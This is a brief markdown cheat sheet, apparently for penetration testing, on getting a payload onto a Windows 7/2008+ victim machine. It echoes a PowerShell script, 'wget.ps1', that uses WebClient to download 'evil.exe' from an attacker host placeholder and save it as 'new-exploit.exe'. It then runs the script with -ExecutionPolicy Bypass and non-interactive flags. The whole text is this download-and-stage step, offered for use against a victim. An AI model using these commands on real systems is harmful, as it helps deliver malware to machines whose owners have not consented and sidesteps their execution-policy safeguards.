## Goals
* For Win7, 2008 and above

## In attacker PC
To create a file "wget.ps1" in victim PC
* echo $storageDir = $pwd > wget.ps1
* echo $webclient = New-Object System.Net.WebClient >>wget.ps1
* echo $url = "http://attacker_ip/evil.exe" >>wget.ps1
* echo $file = "new-exploit.exe" >>wget.ps1
* echo $webclient.DownloadFile($url,$file) >>wget.ps1

## In victim PC
To run script to download file
* powershell.exe -ExecutionPolicy Bypass -NoLogo -NonInteractive -NoProfile -File wget.ps1